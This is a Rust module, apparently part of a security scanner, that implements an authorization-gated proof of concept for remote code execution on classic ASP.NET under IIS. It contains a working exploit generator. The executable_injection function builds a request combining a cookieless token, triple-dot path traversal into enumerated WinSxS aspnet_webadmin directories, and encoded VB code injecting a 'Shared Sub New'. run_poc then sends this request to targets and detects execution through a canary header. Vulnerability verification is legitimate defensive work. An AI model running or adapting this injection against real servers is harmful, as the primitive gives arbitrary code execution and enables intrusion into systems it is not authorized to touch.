//! 注入验证（PoC）：前置条件 + 注入 `Shared Sub New` 并读取执行证据。
//!
//! 与参考实现同构：正文分两半写标记（`NEMESIIS-R` + `CE:`）+ 主机名，响应头回写
//! 本次运行随机 canary（`X-NemesiIS: <nonce>`）。两者都只有代码真正执行才会出现，
//! URL 回显凑不出这个组合。
//!
//! 前置条件三项（基线 / `(X(A))` token / 三点遍历）先跑；注入按 WinSxS 目录逐个
//! 尝试，命中即停。请求全部经 `raw` 模块原样上送。
use super::raw::{Response, Target, send_raw};
use super::{legacy, plans, split_app_file};
use regex::Regex;
use serde::Serialize;
use std::sync::LazyLock;
use std::time::{Duration, Instant};

pub(crate) const STATUS_NOT_RUN: &str = "NOT_RUN";
pub(crate) const STATUS_CONFIRMED: &str = "INJECTION_CONFIRMED";
pub(crate) const STATUS_SUSPECT: &str = "INJECTION_SUSPECT";
pub(crate) const STATUS_PATCHED: &str = "PATCHED";
pub(crate) const STATUS_BLOCKED: &str = "BLOCKED";
pub(crate) const STATUS_ERROR: &str = "ERROR";
pub(crate) const STATUS_SKIPPED: &str = "SKIPPED";

/// 注入代码写回的响应头；值必须等于本次 nonce。
pub(crate) const CANARY_HEADER: &str = "X-NemesiIS";
pub(crate) const DEFAULT_DOTS: usize = 8;

/// 正文回显标记：`NEMESIIS-RCE:<主机名>`。
static MARKER: LazyLock<Regex> =
    LazyLock::new(|| Regex::new("NEMESIIS-RCE:([^\\s<>&\"']{1,63})").unwrap());

/// `aspnet_webadmin/default.aspx` 的 WinSxS 目录名候选表。
///
/// 尾部哈希无法离线推导，只能枚举。顺序：amd64 优先 → 现役 Server 优先 →
/// 离线包 → Win7/Win8/2012 → netfx(2.0/3.5) 排最后。
pub(crate) const WIN_SXS_DIRS: [&str; 35] = [
    // amd64（64 位应用池）
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    // x86（32 位应用池 / WOW64）
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    // netfx- 前缀（.NET 2.0/3.5 组件，多为未压缩 C# 页，命中率低）
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629",
];

#[derive(Debug, Clone, Serialize)]
pub(crate) struct PoCRequest {
    pub method: &'static str,
    pub target: String,
    pub status: u16,
    pub line_len: usize,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub note: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub resp_line: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub request_raw: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub response_raw: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
pub(crate) struct Precheck {
    pub baseline: u16,
    #[serde(skip_serializing_if = "is_zero")]
    pub baseline_len: usize,
    pub cookieless: String,
    pub legacy_path: String,
    #[serde(skip_serializing_if = "is_zero")]
    pub request_line_len: usize,
    pub sent_raw_verbatim: bool,
}

fn is_zero(value: &usize) -> bool {
    *value == 0
}

#[derive(Debug, Clone, Serialize)]
pub(crate) struct PoCResult {
    pub status: String,
    pub message: String,
    pub precheck: Precheck,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub requests: Vec<PoCRequest>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub hints: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub waf_hint: Option<String>,
    pub at: String,
    pub duration_ms: u64,
    /// 与项目既有口径一致：注入确认不等于整体修复/利用结论闭环。
    pub exploitation_confirmed: bool,
}

impl PoCResult {
    fn skipped(message: &str) -> Self {
        PoCResult {
            status: STATUS_SKIPPED.into(),
            message: message.into(),
            precheck: Precheck {
                baseline: 0,
                baseline_len: 0,
                cookieless: legacy::UNKNOWN.into(),
                legacy_path: legacy::UNKNOWN.into(),
                request_line_len: 0,
                sent_raw_verbatim: false,
            },
            requests: vec![],
            hints: vec![],
            waf_hint: None,
            at: now(),
            duration_ms: 0,
            exploitation_confirmed: false,
        }
    }
    pub fn label(&self) -> &'static str {
        match self.status.as_str() {
            STATUS_CONFIRMED => "注入确认",
            STATUS_SUSPECT => "注入疑似",
            STATUS_PATCHED => "未复现",
            STATUS_BLOCKED => "被拦截",
            STATUS_SKIPPED => "已跳过",
            STATUS_ERROR => "验证失败",
            _ => "未验证",
        }
    }
}

fn now() -> String {
    chrono::Utc::now().to_rfc3339_opts(chrono::SecondsFormat::Secs, true)
}

/// canary 长度：8 字节随机小写十六进制。模板预览用等长占位符，保证长度一致。
const NONCE_HEX_LEN: usize = 16;

fn random_nonce() -> String {
    let mut buf = [0u8; 8];
    rand::RngCore::fill_bytes(&mut rand::rngs::OsRng, &mut buf);
    hex::encode(buf)
}

/// 注入体：VB 源码以 `%E2%80%A8`（行分隔符）拼接，引号用全角编码。
fn executable_injection(app_path: &str, nonce: &str, winsxs_dir: &str, dots: usize) -> String {
    let dots = if dots == 0 { DEFAULT_DOTS } else { dots };
    let ls = "%E2%80%A8";
    let lq = "%E2%80%9C";
    let rq = "%E2%80%9D";
    let body = [
        format!(":{rq},1)"),
        "%23If%20P=0".into(),
        "End%20Sub".into(),
        "Shared%20Sub%20New".into(),
        "Dim%20r=HttpContext.Current.Response".into(),
        format!("r.Write({lq}NEMESIIS-R{rq})"),
        format!("r.Write({lq}CE:{rq})"),
        "r.Write(System.Environment.MachineName)".into(),
        format!("r.Headers({lq}{CANARY_HEADER}{rq})={lq}{nonce}{rq}"),
        "r.Flush".into(),
        "r.End".into(),
        "End%20Sub".into(),
        "Sub%20R(__ctrl)".into(),
        "%23Const%20P=1".into(),
        "%23EndIf".into(),
        format!("'{nonce}"),
    ];
    // PathInfo 里 "\\.." 的个数必须正好等于归一化前的段数：
    // 1(注入段) + dots + 4(Windows/WinSxS/<dir>/default.aspx) + 1("s"*42 填充段)。
    let depth = 1 + dots + 4 + 1;
    format!(
        "{app_path}(X(A))/{body}{traverse}/Windows/WinSxS/{winsxs_dir}/default.aspx/{pad}/..?{back}?x",
        body = body.join(ls),
        traverse = "/...".repeat(dots),
        pad = "s".repeat(42),
        back = "\\..".repeat(depth),
    )
}

/// 把 WinSxS 目录名压缩成 `x86 4.0.15920.100` 便于展示。
pub(crate) fn short_winsxs(dir: &str) -> String {
    let mut parts = dir.split('_');
    let arch = parts.next().unwrap_or(dir);
    for part in parts {
        if part.starts_with("4.0.") || part.starts_with("10.0.") || part.starts_with("6.3.") {
            return format!("{arch} {part}");
        }
    }
    dir.to_owned()
}

fn status_rank(status: &str) -> u8 {
    match status {
        STATUS_CONFIRMED => 4,
        STATUS_SUSPECT => 3,
        STATUS_BLOCKED => 2,
        STATUS_PATCHED => 1,
        _ => 0,
    }
}

/// 单个注入响应的结论。canary 为本次运行的随机串。
pub(crate) fn classify_injection(response: &Response, canary: &str) -> (String, String) {
    let body = String::from_utf8_lossy(&response.body).into_owned();
    let low_body = body.to_ascii_lowercase();
    let low_header = response.header_raw.to_ascii_lowercase();
    let blocked = matches!(response.status, 403 | 406 | 429 | 501)
        || low_body.contains("request rejected")
        || low_body.contains("access denied")
        || low_body.contains("modsecurity")
        || low_header.contains("mod_security");
    if blocked {
        return (
            STATUS_BLOCKED.into(),
            format!(
                "请求被拦截层拒绝（HTTP {}），无法判定漏洞状态",
                response.status
            ),
        );
    }
    if !canary.is_empty()
        && response
            .header(CANARY_HEADER)
            .is_some_and(|value| value.trim() == canary)
    {
        return (
            STATUS_CONFIRMED.into(),
            format!(
                "注入的 Shared Sub New 已执行：响应头 {CANARY_HEADER} 回显 canary {canary}（HTTP {}，注入行 {} 字节）",
                response.status, response.request_line_len
            ),
        );
    }
    if let Some(found) = MARKER.find(&body) {
        return (
            STATUS_CONFIRMED.into(),
            format!(
                "注入的 Shared Sub New 已执行：回显 {}（HTTP {}，注入行 {} 字节）",
                found.as_str(),
                response.status,
                response.request_line_len
            ),
        );
    }
    if response.status == 500 {
        let compile = low_body.contains("compiler error")
            || low_body.contains("compilermessage")
            || low_body.contains("bc30")
            || low_body.contains("vbc")
            || low_body.contains("temporary asp.net files");
        return (
            STATUS_SUSPECT.into(),
            if compile {
                "返回 ASP.NET 编译错误（HTTP 500），未回显执行标记，需人工复核".to_owned()
            } else {
                "返回 HTTP 500，但未回显执行标记，可能被 customErrors 遮蔽，需人工复核".into()
            },
        );
    }
    if matches!(response.status, 400 | 404 | 405) {
        return (
            STATUS_PATCHED.into(),
            format!(
                "特制路径未被编译管线接受（HTTP {}），未复现注入",
                response.status
            ),
        );
    }
    (
        STATUS_PATCHED.into(),
        format!(
            "响应与基线一致（HTTP {}），未观察到执行效果",
            response.status
        ),
    )
}

fn precheck_hints(out: &PoCResult) -> Vec<String> {
    let mut hints = Vec::new();
    match out.precheck.cookieless.as_str() {
        legacy::NOT_IN_EFFECT => hints.push(
            "cookieless 未生效：aspnet_filter.dll 可能未加载，或前置层已改写 (X(A)) token".into(),
        ),
        legacy::BLOCKED => {
            hints.push("中间设备拦截了 (X(A)) token：WAF/反向代理可能在归一化或丢弃该片段".into())
        }
        _ => {}
    }
    match out.precheck.legacy_path.as_str() {
        legacy::REJECTED => hints.push(
            "三点遍历被拒：应用可能 targetFramework ≥ 4.6.2，或 Switch.System.IO.UseLegacyPathHandling=false，或已装 2026-12-08 补丁"
                .into(),
        ),
        legacy::BLOCKED => {
            hints.push("中间设备拦截了 ... 遍历：检查 WAF 对连续点号的规则".into())
        }
        _ => {}
    }
    match out.status.as_str() {
        STATUS_PATCHED => hints.extend([
            "确认目标是否已安装 2026-12-08 .NET Framework 累积更新（装完需重启）".to_owned(),
            format!(
                "WinSxS 下 aspnet_webadmin 目录名/版本可能不在内置 {} 个候选内，可用覆盖目录名指定目标机实际目录",
                WIN_SXS_DIRS.len()
            ),
            "确认请求是否被中间层改写了 ? 或反斜杠（本工具已用原始 socket，请核对抓包）".to_owned(),
            "确认目标不是 ASP.NET Core / .NET 5+（不受影响）".to_owned(),
        ]),
        STATUS_BLOCKED => hints.extend([
            "WAF 可能阻断了 %E2%80%A8 / %E2%80%9D / ... 组合：查 WAF 日志确认命中哪条规则".to_owned(),
            "若确需验证，请在自有测试环境绕过 WAF 直连 IIS 复测".to_owned(),
        ]),
        STATUS_SUSPECT => hints.extend([
            "未回显执行标记：可能错误页被定制、或注入点被部分转义，需人工看响应正文与 IIS 日志"
                .to_owned(),
            "若仅返回通用 500：目标可能启用了 customErrors（默认 RemoteOnly），远程看不到错误详情；可在服务器侧临时关闭 customErrors 或查事件日志/IIS 日志确认"
                .to_owned(),
        ]),
        _ => {}
    }
    hints
}

/// 运行参数。默认值全部来自参考实现的默认值。
#[derive(Debug, Clone)]
pub(crate) struct PocOptions {
    /// 覆盖前置探测使用的页面路径。
    pub page: Option<String>,
    /// 注入路径的 `...` 穿越段数量。
    pub dots: usize,
    /// 覆盖 WinSxS 目录名候选。
    pub winsxs: Vec<String>,
    /// 覆盖 Host 头。
    pub host_header: Option<String>,
    /// 逐次授权确认；缺省即跳过。
    pub ack: bool,
}

impl Default for PocOptions {
    fn default() -> Self {
        PocOptions {
            page: None,
            dots: DEFAULT_DOTS,
            winsxs: vec![],
            host_header: None,
            ack: false,
        }
    }
}

/// 对已完成指纹识别的目标执行前置条件 + 注入探测。
pub(crate) async fn run_poc(
    target: &Target,
    page: &str,
    eligible: bool,
    impact_level: &str,
    options: &PocOptions,
) -> PoCResult {
    let started = Instant::now();
    if !options.ack {
        return PoCResult::skipped("未确认授权（需要 --nemes-poc-ack 或页面勾选授权），已跳过");
    }
    if !eligible {
        return PoCResult::skipped("非 IIS + 经典 ASP.NET，无需验证");
    }
    if impact_level == super::LEVEL_NOT_AFFECTED {
        return PoCResult::skipped("版本指纹显示已修复或不在影响面内");
    }

    let page = options.page.clone().unwrap_or_else(|| page.to_owned());
    let page = super::sanitized_page(&page);
    let nonce = random_nonce();
    let dots = if options.dots == 0 {
        DEFAULT_DOTS
    } else {
        options.dots
    };
    let path_plans = plans(&page);
    let (app_path, _) = split_app_file(&page);
    let dirs: Vec<String> = if options.winsxs.is_empty() {
        WIN_SXS_DIRS.iter().map(|d| (*d).to_owned()).collect()
    } else {
        options.winsxs.clone()
    };
    let host_header = options.host_header.as_deref();
    let mut out = PoCResult {
        status: STATUS_NOT_RUN.into(),
        message: String::new(),
        precheck: Precheck {
            baseline: 0,
            baseline_len: 0,
            cookieless: legacy::UNKNOWN.into(),
            legacy_path: legacy::UNKNOWN.into(),
            request_line_len: 0,
            sent_raw_verbatim: true,
        },
        requests: vec![],
        hints: vec![],
        waf_hint: None,
        at: now(),
        duration_ms: 0,
        exploitation_confirmed: false,
    };

    // 1) 基线
    let base = match send_raw(target, &path_plans.baseline, &[], host_header).await {
        Ok(response) => {
            out.requests
                .push(request_row(&path_plans.baseline, "基线", &response));
            response
        }
        Err(error) => {
            out.requests
                .push(failed_row(&path_plans.baseline, "基线", &error));
            out.status = STATUS_ERROR.into();
            out.message = format!("基线请求失败: {error}");
            out.duration_ms = started.elapsed().as_millis() as u64;
            out.hints = precheck_hints(&out);
            return out;
        }
    };
    out.precheck.baseline = base.status;
    out.precheck.baseline_len = base.body.len();

    // 2) (X(A)) token
    let cookieless_status = match send_raw(target, &path_plans.cookieless, &[], host_header).await {
        Ok(response) => {
            out.requests.push(request_row(
                &path_plans.cookieless,
                "(X(A)) token",
                &response,
            ));
            response.status
        }
        Err(error) => {
            out.requests
                .push(failed_row(&path_plans.cookieless, "(X(A)) token", &error));
            0
        }
    };
    // 3) 三点遍历
    let legacy_status = match send_raw(target, &path_plans.legacy, &[], host_header).await {
        Ok(response) => {
            out.requests
                .push(request_row(&path_plans.legacy, "三点遍历", &response));
            response.status
        }
        Err(error) => {
            out.requests
                .push(failed_row(&path_plans.legacy, "三点遍历", &error));
            0
        }
    };
    let (cookieless_state, legacy_state) =
        super::classify_precheck(base.status, cookieless_status, legacy_status);
    out.precheck.cookieless = cookieless_state.to_owned();
    out.precheck.legacy_path = legacy_state.to_owned();

    // 4) 注入：按 WinSxS 目录逐个尝试，命中即停。
    let mut best = (STATUS_ERROR.to_owned(), String::new(), 0usize);
    let mut last_error: Option<String> = None;
    for dir in &dirs {
        let injection = executable_injection(&app_path, &nonce, dir, dots);
        let note = format!("注入探测 {}", short_winsxs(dir));
        let response = match send_raw(target, &injection, &[], host_header).await {
            Ok(response) => {
                out.requests.push(request_row(&injection, &note, &response));
                response
            }
            Err(error) => {
                let text = error.to_string();
                let retryable = ["reset", "timeout", "broken pipe", "EOF"]
                    .iter()
                    .any(|needle| text.contains(needle));
                if retryable {
                    tokio::time::sleep(Duration::from_millis(800)).await;
                }
                match send_raw(target, &injection, &[], host_header).await {
                    Ok(response) => {
                        out.requests.push(request_row(
                            &injection,
                            &format!("{note}（重试）"),
                            &response,
                        ));
                        response
                    }
                    Err(error) => {
                        out.requests.push(failed_row(&injection, &note, &error));
                        last_error = Some(error.to_string());
                        continue;
                    }
                }
            }
        };
        let (status, message) = classify_injection(&response, &nonce);
        let rank = status_rank(&status);
        if rank > status_rank(&best.0) {
            best = (status.clone(), message, response.request_line_len);
        }
        if status == STATUS_CONFIRMED {
            break;
        }
    }
    out.duration_ms = started.elapsed().as_millis() as u64;
    out.precheck.request_line_len = best.2;
    out.status = if best.1.is_empty() {
        STATUS_ERROR.into()
    } else {
        best.0
    };
    out.message = if best.1.is_empty() {
        last_error.map_or_else(
            || "注入探测请求失败（上下文已取消）".into(),
            |error| format!("注入探测请求失败: {error}"),
        )
    } else {
        best.1
    };
    out.exploitation_confirmed = out.status == STATUS_CONFIRMED;
    if out.status == STATUS_BLOCKED {
        out.waf_hint = Some("疑似 WAF / 反向代理拦截，见 hints".into());
    }
    out.hints = precheck_hints(&out);
    out
}

fn request_row(target_path: &str, note: &str, response: &Response) -> PoCRequest {
    PoCRequest {
        method: "GET",
        target: target_path.to_owned(),
        status: response.status,
        line_len: response.request_line_len,
        note: Some(note.to_owned()),
        resp_line: Some(response.status_line.clone()),
        request_raw: Some(response.request_raw.clone()),
        response_raw: Some(response.response_raw.clone()),
    }
}

/// 只打印注入请求模板（Host 用占位符），不发包。对应参考实现 `-raw-dump`。
pub fn template_dump(host: &str, page: &str, dots: usize, winsxs: &[String]) -> String {
    let page = super::sanitized_page(page);
    let (app_path, _) = split_app_file(&page);
    let dots = if dots == 0 { DEFAULT_DOTS } else { dots };
    let dirs: Vec<String> = if winsxs.is_empty() {
        WIN_SXS_DIRS.iter().map(|d| (*d).to_owned()).collect()
    } else {
        winsxs.to_vec()
    };
    let host = if host.is_empty() { "TARGET-HOST" } else { host };
    let mut out = String::new();
    out.push_str("GET ");
    out.push_str(&executable_injection(
        &app_path,
        &"0".repeat(NONCE_HEX_LEN),
        &dirs[0],
        dots,
    ));
    out.push_str(" HTTP/1.1\r\n");
    out.push_str(&format!("Host: {host}\r\n"));
    out.push_str("User-Agent: x2shell-check\r\n");
    out.push_str("Accept: */*\r\nAccept-Encoding: identity\r\nCache-Control: no-cache\r\nConnection: close\r\n\r\n");
    out
}

/// 供界面与命令行展示的模板摘要：页面、穿越段数、候选目录数与首条请求行样例。
pub fn template_summary(
    host: &str,
    page: &str,
    dots: usize,
    winsxs: &[String],
) -> serde_json::Value {
    let page = super::sanitized_page(page);
    let (app_path, _) = split_app_file(&page);
    let dots = if dots == 0 { DEFAULT_DOTS } else { dots };
    let total = if winsxs.is_empty() {
        WIN_SXS_DIRS.len()
    } else {
        winsxs.len()
    };
    let first = winsxs
        .first()
        .cloned()
        .unwrap_or_else(|| WIN_SXS_DIRS[0].to_owned());
    let line = executable_injection(&app_path, &"0".repeat(NONCE_HEX_LEN), &first, dots);
    serde_json::json!({
        "page": page,
        "dots": dots,
        "winsxs_total": total,
        "host": if host.is_empty() { "TARGET-HOST" } else { host },
        "request_line": line,
        "request_line_len": line.len(),
        "canary_header": CANARY_HEADER,
    })
}

fn failed_row(target_path: &str, note: &str, error: &anyhow::Error) -> PoCRequest {
    PoCRequest {
        method: "GET",
        target: target_path.to_owned(),
        status: 0,
        line_len: target_path.len(),
        note: Some(format!("{note}（失败: {error}）")),
        resp_line: None,
        request_raw: None,
        response_raw: None,
    }
}

/// 服务器侧版本核对：解析 `host<TAB>版本` 行并折算影响。
pub(crate) fn parse_version_lines(text: &str) -> Vec<(String, String)> {
    let mut out = Vec::new();
    for line in text.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let (host, payload) = match line.split_once('\t') {
            Some((host, payload)) => (host.to_owned(), payload.to_owned()),
            None => {
                let mut fields = line.split_whitespace();
                let Some(host) = fields.next() else {
                    continue;
                };
                let payload = fields.collect::<Vec<_>>().join(" ");
                (host.to_owned(), payload)
            }
        };
        let host = normalize_host(&host);
        let payload = payload.trim().to_owned();
        if host.is_empty() || payload.is_empty() {
            continue;
        }
        out.push((host, payload));
    }
    out
}

/// `https://a.b:8080/x` → `a.b:8080`。
pub(crate) fn normalize_host(raw: &str) -> String {
    let mut value = raw.trim();
    if let Some(index) = value.find("://") {
        value = &value[index + 3..];
    }
    if let Some(index) = value.find(['/', '?', '#']) {
        value = &value[..index];
    }
    let lowered = value.to_ascii_lowercase();
    // IPv6 字面量保留 "[::1]:8080" 形态，主机名去掉多余方括号。
    if lowered.starts_with('[')
        && let Some(end) = lowered.find(']')
    {
        let host = &lowered[1..end];
        let rest = lowered[end + 1..].trim();
        return format!("{host}{rest}");
    }
    lowered.trim_matches(|c| c == '[' || c == ']').to_owned()
}

/// 核对条目与结果主机是否匹配：条目不带端口时匹配同主机任意端口。
pub(crate) fn host_matches(result_host: &str, entry_host: &str) -> bool {
    let result_host = result_host
        .trim_start_matches('[')
        .trim_end_matches(']')
        .to_ascii_lowercase();
    if result_host == entry_host {
        return true;
    }
    if entry_host.contains(':') {
        return false;
    }
    let result_name = result_host
        .rsplit_once(':')
        .map(|(name, _)| name)
        .unwrap_or(&result_host);
    result_name == entry_host
}

/// 供测试与展示：确认注入行里没有会被客户端改写的字符组合。
#[cfg(test)]
pub(crate) fn injection_preview(app_path: &str, dir: &str, dots: usize) -> String {
    executable_injection(app_path, "0123456789abcdef", dir, dots)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::nemes_iis::raw::Response;

    fn response(status: u16, headers: &[(&str, &str)], body: &str) -> Response {
        Response {
            status_line: format!("HTTP/1.1 {status} X"),
            status,
            headers: headers
                .iter()
                .map(|(k, v)| ((*k).to_owned(), (*v).to_owned()))
                .collect(),
            header_raw: headers
                .iter()
                .map(|(k, v)| format!("{k}: {v}\r\n"))
                .collect(),
            body: body.as_bytes().to_vec(),
            request_line_len: 512,
            ..Response::default()
        }
    }

    #[test]
    fn canary_and_marker_are_the_only_confirmation_paths() {
        let (status, message) =
            classify_injection(&response(200, &[(CANARY_HEADER, "abc123")], "ok"), "abc123");
        assert_eq!(status, STATUS_CONFIRMED);
        assert!(message.contains("abc123"));

        let (status, _) =
            classify_injection(&response(200, &[], "<p>NEMESIIS-RCE:WEB01</p>"), "abc123");
        assert_eq!(status, STATUS_CONFIRMED);

        // canary 不匹配、也没有标记时不能算确认。
        let (status, _) =
            classify_injection(&response(200, &[(CANARY_HEADER, "other")], "ok"), "abc123");
        assert_eq!(status, STATUS_PATCHED);
    }

    #[test]
    fn error_and_block_pages_are_not_confirmed() {
        let (status, _) = classify_injection(&response(500, &[], "Compilation Error"), "");
        assert_eq!(status, STATUS_SUSPECT);
        let (status, _) = classify_injection(&response(500, &[], "generic"), "");
        assert_eq!(status, STATUS_SUSPECT);
        let (status, _) = classify_injection(&response(404, &[], "not found"), "n");
        assert_eq!(status, STATUS_PATCHED);
        let (status, _) = classify_injection(
            &response(403, &[("Server", "mod_security")], "Request rejected"),
            "n",
        );
        assert_eq!(status, STATUS_BLOCKED);
        // 500 上的标记仍然算确认：执行证据优先。
        let (status, _) = classify_injection(&response(500, &[], "NEMESIIS-RCE:HOST1"), "n");
        assert_eq!(status, STATUS_CONFIRMED);
    }

    #[test]
    fn injection_path_carries_expected_shape_and_no_bare_backslash_in_url() {
        let path = injection_preview("/owa/auth/", WIN_SXS_DIRS[0], 8);
        assert!(path.starts_with("/owa/auth/(X(A))/:%E2%80%9D,1)"));
        assert!(path.contains("%23If%20P=0"));
        assert!(path.contains("%E2%80%A8"));
        assert_eq!(path.matches("/...").count(), 8);
        assert!(path.contains("/Windows/WinSxS/amd64_netfx4-"));
        assert!(path.contains("/default.aspx/"));
        assert!(path.contains("?x"));
        // 反斜杠只出现在 ? 之后的 PathInfo 段
        let (url_part, rest) = path.split_once('?').unwrap();
        assert!(!url_part.contains('\\'));
        assert_eq!(rest.matches("\\..").count(), 1 + 8 + 4 + 1);
        assert_eq!(short_winsxs(WIN_SXS_DIRS[0]), "amd64 4.0.14305.0");
    }

    #[test]
    fn version_lines_and_host_matching_follow_the_reference_rules() {
        let lines = parse_version_lines(
            "# comment\nhttps://a.example.com:8443/x\t4.8.4813.0\na.example.com  528372\n[::1]:8080 release=528372\n\nbroken\n",
        );
        assert_eq!(lines.len(), 3);
        assert_eq!(lines[0].0, "a.example.com:8443");
        assert_eq!(lines[1].1, "528372");
        assert_eq!(lines[2].0, "::1:8080");
        assert!(host_matches("a.example.com:8080", "a.example.com"));
        assert!(!host_matches("a.example.com:8080", "a.example.com:443"));
        assert!(host_matches("a.example.com:8080", "a.example.com:8080"));
    }

    #[test]
    fn template_dump_matches_the_real_request_shape() {
        let dump = template_dump("TARGET-HOST", "/Default.aspx", 8, &[]);
        assert!(dump.starts_with("GET /(X(A))/"));
        assert!(dump.contains("Host: TARGET-HOST\r\n"));
        assert!(dump.ends_with("Connection: close\r\n\r\n"));
        let line = dump
            .lines()
            .next()
            .unwrap()
            .trim_end_matches("\r")
            .trim_end_matches(" HTTP/1.1")
            .trim_start_matches("GET ");
        // 占位 canary 与真实 canary 等长，且与实际注入使用同一个应用前缀，长度必须一致。
        let (app_path, _) = split_app_file("/Default.aspx");
        let real = executable_injection(&app_path, &"a".repeat(NONCE_HEX_LEN), WIN_SXS_DIRS[0], 8);
        assert_eq!(line.len(), real.len());
        let summary = template_summary("TARGET-HOST", "/Default.aspx", 8, &[]);
        assert_eq!(summary["winsxs_total"], 35);
        assert_eq!(summary["request_line_len"], real.len());
    }

    #[test]
    fn every_winsxs_candidate_is_plausible() {
        assert_eq!(WIN_SXS_DIRS.len(), 35);
        for dir in WIN_SXS_DIRS {
            assert!(dir.contains("-aspnet_webadmin_"));
            assert!(dir.contains("_none_"));
            assert!(
                crate::nemes_iis::parse_version(dir.rsplit('_').next().unwrap_or("")).is_none()
            );
        }
    }
}
